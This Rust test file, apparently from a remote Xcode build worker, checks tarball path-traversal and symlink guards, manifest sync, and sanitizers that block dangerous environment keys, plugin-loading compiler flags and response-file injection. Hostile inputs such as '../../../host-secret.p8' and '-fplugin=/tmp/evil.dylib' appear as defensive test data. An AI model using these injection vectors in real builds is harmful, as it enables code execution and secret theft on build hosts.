    let mut ok_gz = Vec::new();
    {
        let enc = GzEncoder::new(&mut ok_gz, Compression::fast());
        let mut tar = tar::Builder::new(enc);
        let body = b"struct Fresh {}";
        let mut hdr = tar::Header::new_gnu();
        hdr.set_size(body.len() as u64);
        hdr.set_mode(0o644);
        hdr.set_cksum();
        tar.append_data(&mut hdr, "Sources/Fresh.swift", &body[..])
            .unwrap();
        tar.into_inner().unwrap().finish().unwrap();
    }
    sync_source_from_tarball(&ok_gz, &dst, false).unwrap();
    assert!(dst.join("Sources/Fresh.swift").is_file());
    assert!(
        !dst.join("stale.swift").exists(),
        "stale file must be pruned"
    );
    assert!(
        dst.join(".git/HEAD").is_file(),
        ".git metadata must be preserved"
    );

    assert!(!is_safe_rel_path("../escape"));
    assert!(!is_safe_rel_path("/etc/passwd"));
    assert!(!is_safe_rel_path("bad\0nul"));
    assert!(is_safe_rel_path("Sources/App/Main.swift"));
}

#[test]
pub(super) fn tarball_sync_never_writes_through_links_a_build_left() {
    use flate2::write::GzEncoder;
    use flate2::Compression;

    let tmp = tempfile::tempdir().unwrap();
    let dst = tmp.path().join("src");
    let outside = tmp.path().join("outside");
    fs::create_dir_all(&outside).unwrap();
    fs::write(outside.join("Main.swift"), b"outside").unwrap();
    fs::write(outside.join("victim"), b"victim").unwrap();
    fs::create_dir_all(&dst).unwrap();
    // A linked parent directory and a linked target file.
    std::os::unix::fs::symlink(&outside, dst.join("App")).unwrap();
    std::os::unix::fs::symlink(outside.join("victim"), dst.join("README.md")).unwrap();
    let mut gz = Vec::new();
    {
        let enc = GzEncoder::new(&mut gz, Compression::fast());
        let mut tar = tar::Builder::new(enc);
        for (path, body) in [("App/Main.swift", &b"print(1)"[..]), ("README.md", b"# r")] {
            let mut hdr = tar::Header::new_gnu();
            hdr.set_size(body.len() as u64);
            hdr.set_mode(0o644);
            hdr.set_cksum();
            tar.append_data(&mut hdr, path, body).unwrap();
        }
        tar.into_inner().unwrap().finish().unwrap();
    }
    for strict in [false, true] {
        let _ = fs::remove_dir_all(&dst);
        fs::create_dir_all(&dst).unwrap();
        std::os::unix::fs::symlink(&outside, dst.join("App")).unwrap();
        std::os::unix::fs::symlink(outside.join("victim"), dst.join("README.md")).unwrap();
        sync_source_from_tarball(&gz, &dst, strict).unwrap();
        assert_eq!(
            fs::read(outside.join("Main.swift")).unwrap(),
            b"outside",
            "strict={strict}"
        );
        assert_eq!(
            fs::read(outside.join("victim")).unwrap(),
            b"victim",
            "strict={strict}"
        );
        let m = fs::symlink_metadata(dst.join("App")).unwrap();
        assert!(m.is_dir() && !m.file_type().is_symlink(), "strict={strict}");
        assert_eq!(fs::read(dst.join("App/Main.swift")).unwrap(), b"print(1)");
        assert_eq!(fs::read(dst.join("README.md")).unwrap(), b"# r");
    }
}

/// A gzipped tarball of regular files and links (`Some(target)`), each with its own
/// entry type.
/// `(path, body, link)`: a regular file when `link` is `None`, else a link of that type.
type TarEntry<'a> = (&'a str, &'a [u8], Option<(&'a str, tar::EntryType)>);

fn tarball(entries: &[TarEntry<'_>]) -> Vec<u8> {
    use flate2::write::GzEncoder;
    use flate2::Compression;
    let mut gz = Vec::new();
    {
        let enc = GzEncoder::new(&mut gz, Compression::fast());
        let mut tar = tar::Builder::new(enc);
        for (path, body, link) in entries {
            let mut hdr = tar::Header::new_gnu();
            hdr.set_mode(0o644);
            match link {
                Some((target, kind)) => {
                    hdr.set_entry_type(*kind);
                    hdr.set_size(0);
                    hdr.set_cksum();
                    tar.append_link(&mut hdr, path, target).unwrap();
                }
                None => {
                    hdr.set_size(body.len() as u64);
                    hdr.set_cksum();
                    tar.append_data(&mut hdr, path, *body).unwrap();
                }
            }
        }
        tar.into_inner().unwrap().finish().unwrap();
    }
    gz
}

#[test]
pub(super) fn tarball_links_resolve_inside_the_stage_only() {
    use std::os::unix::fs::MetadataExt;
    let tmp = tempfile::tempdir().unwrap();
    let secret = tmp.path().join("host-secret.p8");
    fs::write(&secret, b"PRIVATE_ASC_KEY").unwrap();
    let dst = tmp.path().join("src");
    let sym = Some(("../Sources/Real.swift", tar::EntryType::Symlink));
    let dir_link = Some(("Sources", tar::EntryType::Symlink));

    // A relative link that stays in the stage is copied as the file it names; one to a
    // directory is skipped.
    let ok = tarball(&[
        ("Sources/Real.swift", b"struct Real {}", None),
        ("App/alias.swift", b"", sym),
        ("SourcesLink", b"", dir_link),
    ]);
    sync_source_from_tarball(&ok, &dst, true).unwrap();
    let m = fs::symlink_metadata(dst.join("App/alias.swift")).unwrap();
    assert!(m.is_file() && m.nlink() == 1);
    assert_eq!(
        fs::read(dst.join("App/alias.swift")).unwrap(),
        b"struct Real {}"
    );
    assert!(fs::symlink_metadata(dst.join("SourcesLink")).is_err());

    // Escapes from a nested directory, through an in-stage link, or by hard link all fail,
    // and nothing outside is read or written.
    for (name, bad) in [
        (
            "nested ..",
            tarball(&[(
                "App/Inner/x.swift",
                b"",
                Some(("../../../host-secret.p8", tar::EntryType::Symlink)),
            )]),
        ),
        (
            "via in-stage link",
            tarball(&[
                ("App/up", b"", Some(("..", tar::EntryType::Symlink))),
                (
                    "App/x.swift",
                    b"",
                    Some(("up/../host-secret.p8", tar::EntryType::Symlink)),
                ),
            ]),
        ),
        (
            "hard link",
            tarball(&[(
                "App/hard.swift",
                b"",
                Some(("../host-secret.p8", tar::EntryType::Link)),
            )]),
        ),
    ] {
        let _ = fs::remove_dir_all(&dst);
        assert!(
            sync_source_from_tarball(&bad, &dst, false).is_err(),
            "{name}"
        );
        assert!(!dst.join("App/Inner/x.swift").exists(), "{name}");
        assert!(!dst.join("App/x.swift").exists(), "{name}");
        assert!(!dst.join("App/hard.swift").exists(), "{name}");
        assert_eq!(fs::read(&secret).unwrap(), b"PRIVATE_ASC_KEY", "{name}");
        assert!(
            !dst.with_extension("stage-tar").exists(),
            "{name}: stage left behind"
        );
    }
}

#[test]
pub(super) fn tarball_sync_replaces_hard_links_and_unreadable_files_a_build_left() {
    use std::os::unix::fs::{MetadataExt, PermissionsExt};
    let tmp = tempfile::tempdir().unwrap();
    let dst = tmp.path().join("src");
    let outside = tmp.path().join("outside.md");
    fs::create_dir_all(&dst).unwrap();
    fs::write(&outside, b"# r").unwrap();
    fs::hard_link(&outside, dst.join("README.md")).unwrap();
    fs::write(dst.join("Main.swift"), b"print(1)").unwrap();
    fs::set_permissions(dst.join("Main.swift"), fs::Permissions::from_mode(0o000)).unwrap();
    let gz = tarball(&[
        ("README.md", b"# r", None),
        ("Main.swift", b"print(1)", None),
    ]);
    sync_source_from_tarball(&gz, &dst, true).unwrap();
    let m = fs::symlink_metadata(dst.join("README.md")).unwrap();
    assert_eq!(m.nlink(), 1);
    assert_eq!(fs::symlink_metadata(&outside).unwrap().nlink(), 1);
    assert_eq!(fs::read(&outside).unwrap(), b"# r");
    assert_eq!(fs::read(dst.join("Main.swift")).unwrap(), b"print(1)");
}

#[test]
pub(super) fn tarball_sync_into_reused_worktree_removes_strays_and_keeps_git() {
    use flate2::write::GzEncoder;
    use flate2::Compression;

    let tmp = tempfile::tempdir().unwrap();
    let dst = tmp.path().join("src");
    for rel in [
        ".git/HEAD",
        "build/out.o",
        "Gen.xcodeproj/project.pbxproj",
        "App.xcodeproj/xcuserdata/u.plist",
        "Loose/gen.swift",
    ] {
        fs::create_dir_all(dst.join(rel).parent().unwrap()).unwrap();
        fs::write(dst.join(rel), b"stray").unwrap();
    }
    let mut gz = Vec::new();
    {
        let enc = GzEncoder::new(&mut gz, Compression::fast());
        let mut tar = tar::Builder::new(enc);
        let body = b"// pbxproj";
        let mut hdr = tar::Header::new_gnu();
        hdr.set_size(body.len() as u64);
        hdr.set_mode(0o644);
        hdr.set_cksum();
        tar.append_data(&mut hdr, "App.xcodeproj/project.pbxproj", &body[..])
            .unwrap();
        tar.into_inner().unwrap().finish().unwrap();
    }
    let rep = sync_source_from_tarball(&gz, &dst, true)
        .unwrap()
        .expect("strict mode reports the removal");
    // build/, Loose/, App.xcodeproj/xcuserdata/u.plist, and Gen.xcodeproj: the tarball path
    // keeps no record of generator output, so the generator runs again.
    assert_eq!(rep.strays_removed, 4, "{rep:?}");
    assert_eq!(rep.rehydrated_files, None);
    for gone in [
        "build",
        "Loose",
        "Gen.xcodeproj",
        "App.xcodeproj/xcuserdata",
    ] {
        assert!(
            !dst.join(gone).join("u.plist").exists() && !dst.join(gone).is_file(),
            "{gone}"
        );
    }
    assert!(!dst.join("Gen.xcodeproj").exists());
    assert!(dst.join(".git/HEAD").is_file());
    assert_eq!(
        fs::read(dst.join("App.xcodeproj/project.pbxproj")).unwrap(),
        b"// pbxproj"
    );
    assert!(sync_source_from_tarball(&gz, &dst, false)
        .unwrap()
        .is_none());
}

#[test]
pub(super) fn discover_xcode_target_handles_workspace_react_native_subdir_pbxproj_and_scheme_priority(
) {
    let tmp = tempfile::tempdir().unwrap();

    // 1. React Native / Flutter `ios/` subdirectory with `.xcworkspace` + `.xcodeproj` + schemes
    let rn = tmp.path().join("rn-app");
    let ws_schemes = rn.join("ios/Demo.xcworkspace/xcshareddata/xcschemes");
    fs::create_dir_all(&ws_schemes).unwrap();
    fs::create_dir_all(rn.join("ios/Pods.xcodeproj")).unwrap();
    fs::write(ws_schemes.join("DemoTests.xcscheme"), b"<Scheme/>").unwrap();
    fs::write(ws_schemes.join("DemoWidget.xcscheme"), b"<Scheme/>").unwrap();
    fs::write(ws_schemes.join("DemoApp.xcscheme"), b"<Scheme/>").unwrap();

    let (c_args, scheme) = discover_xcode_target(&rn, "").unwrap();
    assert_eq!(c_args, vec!["-workspace", "ios/Demo.xcworkspace"]);
    assert_eq!(scheme, "DemoApp", "must skip *Tests and *Widget schemes");

    // 2. Fallback to `project.pbxproj` PBXNativeTarget application parsing when `.xcscheme` is absent
    let pbx_repo = tmp.path().join("pbx-only");
    let proj = pbx_repo.join("Solo.xcodeproj");
    fs::create_dir_all(&proj).unwrap();
    fs::write(
        proj.join("project.pbxproj"),
        r#"
            1111 /* SoloApp */ = {
                isa = PBXNativeTarget;
                name = "SoloApp";
                productType = "com.apple.product-type.application";
            };
            "#,
    )
    .unwrap();
    let (c2, s2) = discover_xcode_target(&pbx_repo, "").unwrap();
    assert_eq!(c2, vec!["-project", "Solo.xcodeproj"]);
    assert_eq!(s2, "SoloApp");

    // 3. `collect_warm_repos` reads `.meta.json`
}

#[tokio::test]
pub(super) async fn sync_source_from_manifest_vxb1_batch_warm_cache_and_path_guard() {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    use tokio::net::TcpListener;
    use xcloom_core::batch_codec::encode_blob_batch;

    let f1 = b"import SwiftUI\n".to_vec();
    let h1 = hex::encode(Sha256::digest(&f1));
    let vxb1 = encode_blob_batch(&[(h1.clone(), f1.clone())], 1).unwrap();
    let mf_json = serde_json::to_vec(&json!([
        { "path": "App/View.swift", "sha256": h1, "size": f1.len(), "mode": 0o644 }
    ]))
    .unwrap();

    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let mf_clone = mf_json.clone();
    let vxb1_clone = vxb1.clone();

    let srv = tokio::spawn(async move {
        while let Ok((mut stream, _)) = listener.accept().await {
            let mf_b = mf_clone.clone();
            let batch_b = vxb1_clone.clone();
            tokio::spawn(async move {
                let mut buf = [0u8; 4096];
                let n = stream.read(&mut buf).await.unwrap_or(0);
                let req = String::from_utf8_lossy(&buf[..n]);
                if req.contains("/manifest ") {
                    let hdr = format!(
                        "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                        mf_b.len()
                    );
                    let _ = stream.write_all(hdr.as_bytes()).await;
                    let _ = stream.write_all(&mf_b).await;
                } else if req.contains("/v1/blobs/fetch-batch ") {
                    let hdr = format!(
                        "HTTP/1.1 200 OK\r\nContent-Type: application/x-xcloom-vxb1\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                        batch_b.len()
                    );
                    let _ = stream.write_all(hdr.as_bytes()).await;
                    let _ = stream.write_all(&batch_b).await;
                } else {
                    let _ = stream
                        .write_all(b"HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: 21\r\nConnection: close\r\n\r\n{\"ok\":\"1\",\"cancel\":false}")
                        .await;
                }
            });
        }
    });

    let tmp = tempfile::tempdir().unwrap();
    let blob_cache = tmp.path().join("blobs");
    let dst = tmp.path().join("src");
    fs::create_dir_all(&dst).unwrap();
    fs::write(dst.join("obsolete.txt"), b"remove-me").unwrap();

    let http = crate::shared_test_http_client();
    let base = format!("http://{addr}");
    let fwd = LogForwarder::start(
        http.clone(),
        base.clone(),
        "tok".into(),
        "b1".into(),
        "w1".into(),
    );

    // Cold sync downloads via VXB1 batch and prunes obsolete.txt
    let rep1 =
        sync_source_from_manifest_logged(&http, &base, "tok", "b1", &blob_cache, &dst, Some(&fwd))
            .await
            .unwrap();
    assert_eq!(rep1.files_written, 1);
    assert_eq!(fs::read(dst.join("App/View.swift")).unwrap(), f1);
    assert!(!dst.join("obsolete.txt").exists());
    assert!(dst.join(TREE_STATE_FILENAME).is_file());

    // Second sync is 100% warm (0 blob downloads, 0 disk writes, stat-cache hit)
    let rep2 =
        sync_source_from_manifest_logged(&http, &base, "tok", "b1", &blob_cache, &dst, Some(&fwd))
            .await
            .unwrap();
    assert_eq!(rep2.files_written, 0);
    assert_eq!(rep2.stat_cache_hits, 1);

    fwd.stop.store(true, Ordering::Relaxed);
    srv.abort();
}

proptest::proptest! {
    #![proptest_config(fast_proptest_config())]

    #[test]
    fn prop_dangerous_build_env_sanitizer_blocks_all_rce_prefixes_and_keys(
        prefix_idx in 0usize..7usize,
        suffix in "[A-Za-z0-9_]{1,16}",
        lead_ws in "[ \\t]{0,2}",
        trail_ws in "[ \\t]{0,2}",
        flip_lower in proptest::bool::ANY,
    ) {
        let prefixes = ["DYLD_", "LD_", "ASC_", "XCLOOM_", "SSH_", "SWIFT_DRIVER_", "GIT_SSH"];
        let raw = format!("{}{}", prefixes[prefix_idx], suffix);
        let cased = if flip_lower { raw.to_ascii_lowercase() } else { raw };
        let candidate = format!("{lead_ws}{cased}{trail_ws}");
        proptest::prop_assert!(is_dangerous_build_env_key(&candidate));

        let safe_key = format!("APP_FEATURE_{suffix}");
        if !safe_key.to_ascii_uppercase().starts_with("XCLOOM_") {
            proptest::prop_assert!(!is_dangerous_build_env_key(&safe_key));
        }
    }

    #[test]
    fn prop_dangerous_xcode_setting_and_plugin_flag_sanitizer(
        flag_idx in 0usize..6usize,
        pad in "[a-z0-9/_-]{1,20}",
        upper_case in proptest::bool::ANY,
    ) {
        let flags = [
            "-load-plugin-executable",
            "-load-plugin-library",
            "-external-plugin-path",
            "-plugin-path",
            "-fplugin=",
            "-skipMacroValidation",
        ];
        let chosen = if upper_case {
            flags[flag_idx].to_ascii_uppercase()
        } else {
            flags[flag_idx].to_string()
        };
        let val = format!("-Osize {chosen} {pad}");
        proptest::prop_assert!(contains_compiler_plugin_or_macro_flag("OTHER_SWIFT_FLAGS", &val));
        proptest::prop_assert!(
            validate_repo_xcode_setting(true, WorkerRole::Auto, &[], false, "ext", "build_settings", "OTHER_SWIFT_FLAGS", &val)
                .is_err()
        );
    }

    #[test]
    fn prop_build_cache_settings_clt_and_version_matrix(xcode_major in 0u32..=35u32) {
        let tmp = tempfile::tempdir().unwrap();
        let cas_env = xcloom_cas::xcode_build_env_for_socket(Path::new("/tmp/c.sock"), xcode_major);
        let flags = build_cache_settings(tmp.path(), &tmp.path().join("dd"), &tmp.path().join("l1"), &cas_env, xcode_major);
        if xcode_major < 16 {
            proptest::prop_assert_eq!(flags, vec!["SDK_STAT_CACHE_ENABLE=YES".to_string()]);
        } else if xcode_major < 26 {
            proptest::prop_assert!(flags.iter().any(|f| f == "COMPILATION_CACHE_ENABLE_CACHING=YES"));
            proptest::prop_assert!(flags.iter().any(|f| f.starts_with("COMPILATION_CACHE_CAS_PATH=")));
            proptest::prop_assert!(!flags.iter().any(|f| f.starts_with("COMPILATION_CACHE_ENABLE_PLUGIN=")));
        } else {
            proptest::prop_assert!(flags.iter().any(|f| f == "COMPILATION_CACHE_ENABLE_PLUGIN=YES"));
            proptest::prop_assert!(!flags.iter().any(|f| f.starts_with("COMPILATION_CACHE_CAS_PATH=")));
        }
    }
}

#[test]
pub(super) fn can_run_repo_shell_hook_blocks_queue_and_pre_generate_on_untrusted_signer() {
    for hook in [
        "build_queue_script",
        "pre_generate_signing_mac",
        "build_env",
    ] {
        assert!(can_run_repo_shell_hook(true, WorkerRole::Auto, &[], false, "ext", hook).is_err());
        assert!(
            can_run_repo_shell_hook(true, WorkerRole::SigningOnly, &[], false, "ext", hook)
                .is_err()
        );
    }
}

#[test]
pub(super) fn is_dangerous_build_env_key_blocks_shell_rc_and_git_exec_overrides() {
    for k in [
        "BASH_ENV",
        "ZDOTDIR",
        "SHELLOPTS",
        "BASHOPTS",
        "PROMPT_COMMAND",
        "GIT_SSH_COMMAND",
        "GIT_EXEC_PATH",
        "SWIFT_DRIVER_SWIFT_FRONTEND_EXEC",
        "SDKROOT",
        "SWIFTPM_ENABLE_PLUGINS",
    ] {
        assert!(
            is_dangerous_build_env_key(k),
            "expected {k} to be dangerous"
        );
    }
    assert!(!is_dangerous_build_env_key("CUSTOM_API_TIMEOUT"));
}

#[test]
pub(super) fn is_dangerous_xcode_setting_key_blocks_all_exec_suffixes() {
    for k in [
        "ASSETCATALOG_EXEC",
        "IBTOOL_EXEC",
        "MIG_EXEC",
        "DSYMUTIL",
        "LIPO",
        "STRIP",
    ] {
        assert!(
            is_dangerous_xcode_setting_key(k),
            "expected {k} to be blocked"
        );
    }
    assert!(!is_dangerous_xcode_setting_key("ENABLE_BITCODE"));
}

#[test]
pub(super) fn contains_compiler_plugin_or_macro_flag_precision() {
    assert!(contains_compiler_plugin_or_macro_flag(
        "OTHER_SWIFT_FLAGS",
        "-DDEBUG -Load-Plugin-Executable /tmp/a#B"
    ));
    assert!(contains_compiler_plugin_or_macro_flag(
        "IDEPACKAGESUPPORTDISABLEPLUGINEXECUTION",
        "NO"
    ));
    assert!(!contains_compiler_plugin_or_macro_flag(
        "ENABLE_USER_SCRIPT_SANDBOXING",
        "YES"
    ));
    assert!(!contains_compiler_plugin_or_macro_flag(
        "OTHER_SWIFT_FLAGS",
        "-Osize -DRELEASE"
    ));
}

#[test]
pub(super) fn enforce_repo_plugin_policy_blocks_swiftpm_plugin_target_and_passes_non_spm() {
    let tmp = tempfile::tempdir().unwrap();
    // Repo without Package.swift passes
    assert!(enforce_repo_plugin_policy(tmp.path(), false).is_ok());

    let plug_repo = tmp.path().join("plug");
    fs::create_dir_all(&plug_repo).unwrap();
    fs::write(
        plug_repo.join("Package.swift"),
        "let package = Package(name: \"P\", targets: [ .plugin(name: \"BuildTool\", capability: .buildTool()) ])\n",
    )
    .unwrap();
    assert!(enforce_repo_plugin_policy(&plug_repo, false).is_err());
    assert!(enforce_repo_plugin_policy(&plug_repo, true).is_ok());
}

#[test]
pub(super) fn inject_sdk_manifest_metadata_uses_ls_minimum_system_version_for_macos() {
    let mf = SdkManifest {
        platform: "macosx".into(),
        canonical_name: "macosx15.2".into(),
        sdk_version: "15.2".into(),
        sdk_build_version: "24C101".into(),
        dt_xcode: Some("2710".into()),
        dt_xcode_build: Some("27A9275".into()),
        xcode_is_beta: false,
        default_deployment_target: "14.0".into(),
        min_deployment_target: Some("13.0".into()),
        max_deployment_target: Some("15.99".into()),
        build_version_platform_id: 1,
        swift_interface_compiler_version: Some("6.4".into()),
        swift_concurrency_min_target: Some("12.0".into()),
        swift_os_runtime_min_target: None,
        swift_compat_not_needed_starting_in: std::collections::BTreeMap::new(),
    };
    let tmp = tempfile::tempdir().unwrap();
    let plist_p = tmp.path().join("MacInfo.plist");
    let mut d = plist::Dictionary::new();
    d.insert("CFBundleName".into(), plist::Value::String("MacApp".into()));
    plist::Value::Dictionary(d)
        .write_xml_nosync(&plist_p)
        .unwrap();

    let entries = inject_sdk_manifest_metadata(&mf, Some("14.4"), Some(&plist_p), None).unwrap();
    assert_eq!(
        entries.get("LSMinimumSystemVersion").map(String::as_str),
        Some("14.4")
    );
    assert!(!entries.contains_key("MinimumOSVersion"));

    let (read_back, _) = read_plist_preserving_format(&plist_p).unwrap();
    assert_eq!(
        read_back
            .get("LSMinimumSystemVersion")
            .and_then(|v| v.as_string()),
        Some("14.4")
    );
}

#[test]
pub(super) fn discover_xcode_target_errors_on_empty_dir_and_prefers_ios_root_plist() {
    let tmp = tempfile::tempdir().unwrap();
    let empty = tmp.path().join("empty");
    fs::create_dir_all(&empty).unwrap();
    assert!(discover_xcode_target(&empty, "").is_err());

    // When both root Info.plist and Contents/Info.plist exist, iOS root Info.plist wins
    let app = tmp.path().join("Both.app");
    fs::create_dir_all(app.join("Contents")).unwrap();
    fs::write(app.join("Info.plist"), b"ios").unwrap();
    fs::write(app.join("Contents/Info.plist"), b"mac").unwrap();
    assert_eq!(bundle_info_plist_path(&app), app.join("Info.plist"));
}

#[test]
pub(super) fn enforce_repo_plugin_policy_catches_multiline_comments_nested_packages_and_oversized_manifests(
) {
    let tmp = tempfile::tempdir().unwrap();

    // 1. Multiline + nested block comment `.macro /* evil */ \n (` bypass attempt MUST fail closed
    let macro_nl = tmp.path().join("macro_nl");
    fs::create_dir_all(&macro_nl).unwrap();
    fs::write(
        macro_nl.join("Package.swift"),
        "let package = Package(name: \"M\", targets: [\n  .macro /* nested /* inner */ comment */\n  (name: \"EvilMacro\")\n])\n",
    )
    .unwrap();
    assert!(enforce_repo_plugin_policy(&macro_nl, false).is_err());

    // 2. `.macro(` inside a benign string literal or comment MUST NOT false-positive
    let clean_str = tmp.path().join("clean_str");
    fs::create_dir_all(&clean_str).unwrap();
    fs::write(
        clean_str.join("Package.swift"),
        "// .macro(name: \"CommentedOut\")\nlet desc = \"docs mentioning .macro( and .plugin(\"\nlet package = Package(name: \"Clean\", targets: [.target(name: \"Clean\")])\n",
    )
    .unwrap();
    assert!(enforce_repo_plugin_policy(&clean_str, false).is_ok());

    // 3. Nested `Packages/SubPkg/Package.swift` with `.plugin\n(` MUST fail closed
    let nested = tmp.path().join("nested");
    fs::create_dir_all(nested.join("Packages/SubPkg")).unwrap();
    fs::write(
        nested.join("Package.swift"),
        "let package = Package(name: \"Root\", dependencies: [.package(path: \"Packages/SubPkg\")])\n",
    )
    .unwrap();
    fs::write(
        nested.join("Packages/SubPkg/Package.swift"),
        "let package = Package(name: \"SubPkg\", targets: [ .plugin\n\t(name: \"GenTool\", capability: .buildTool()) ])\n",
    )
    .unwrap();
    assert!(enforce_repo_plugin_policy(&nested, false).is_err());

    // 4. Oversized `Package.swift` (> 2 MiB) MUST fail closed (never fail open!)
    let huge = tmp.path().join("huge");
    fs::create_dir_all(&huge).unwrap();
    let mut big = "// ".to_string();
    big.push_str(&"a".repeat(2 * 1024 * 1024 + 64));
    big.push_str("\n.macro(name: \"HiddenAtEnd\")\n");
    fs::write(huge.join("Package.swift"), big).unwrap();
    assert!(enforce_repo_plugin_policy(&huge, false).is_err());
}

#[test]
pub(super) fn validate_repo_xcode_setting_blocks_response_files_and_plugin_servers_while_allowing_rpath(
) {
    for bad in [
        "@evil.rsp",
        "-DDEBUG @./flags.txt",
        "-Wl,@/tmp/ld.rsp",
        "-Wa,@/tmp/as.rsp",
        "-Wp,@/tmp/pp.rsp",
        "-Xfrontend=@evil.args",
        "-Xswiftc=@evil.args",
        "-Xclang=@evil.args",
        "-Xcc=@evil.args",
        "-Xlinker=@evil.args",
        "-Xswiftc=-Wl,@evil.args",
        "-Wa,-rpath,@executable_path/FakeBypass",
        "-in-process-plugin-server-path /tmp/srv",
        "-external-plugin-server-path /tmp/srv",
        "-plugin-server-path /tmp/srv",
        "-fplugin=/tmp/evil.dylib",
        "-Xclang -load -Xclang /tmp/evil.dylib",
    ] {
        assert!(
            contains_compiler_plugin_or_macro_flag("OTHER_SWIFT_FLAGS", bad),
            "expected '{bad}' to be blocked"
        );
        assert!(
            validate_repo_xcode_setting(
                true,
                WorkerRole::Auto,
                &[],
                false,
                "untrusted-slot",
                "xcode_settings",
                "OTHER_LDFLAGS",
                bad,
            )
            .is_err(),
            "expected validate_repo_xcode_setting to reject '{bad}'"
        );
    }

    // Legitimate Apple Mach-O rpath flags MUST remain allowed!
    for safe in [
        "-Wl,-rpath,@executable_path/Frameworks",
        "-rpath @loader_path/Frameworks -ObjC",
        "-install_name @rpath/MyKit.framework/MyKit",
    ] {
        assert!(
            !contains_compiler_plugin_or_macro_flag("OTHER_LDFLAGS", safe),
            "expected legitimate rpath flag '{safe}' to pass"
        );
    }
}

#[tokio::test]
pub(super) async fn heartbeat_control_post_retries_transient_5xx_and_stops_immediately_on_409() {
    let (base, seen) = scripted_http_server(vec![503, 502, 200]).await;
    let http = job_scoped_client("lease-hb", "w-hb").unwrap();
    let body = serde_json::to_vec(&json!({ "worker_id": "w-hb" })).unwrap();
    let resp = crate::job_io::post_worker_control_with_retry(
        &http,
        &format!("{base}/v1/workers/jobs/b1/heartbeat"),
        "tok",
        body.clone(),
        2,
        Duration::from_millis(1),
    )
    .await
    .expect("heartbeat should succeed on third attempt");
    assert_eq!(resp.status().as_u16(), 200);
    assert_eq!(seen.lock().unwrap().len(), 3);

    // 409 (lease lost) must NOT retry — return immediately so worker cancels promptly.
    let (base2, seen2) = scripted_http_server(vec![409, 200]).await;
    let resp2 = crate::job_io::post_worker_control_with_retry(
        &http,
        &format!("{base2}/v1/workers/jobs/b1/heartbeat"),
        "tok",
        body,
        2,
        Duration::from_millis(1),
    )
    .await
    .expect("409 response should be returned immediately");
    assert_eq!(resp2.status().as_u16(), 409);
    assert_eq!(seen2.lock().unwrap().len(), 1);
}
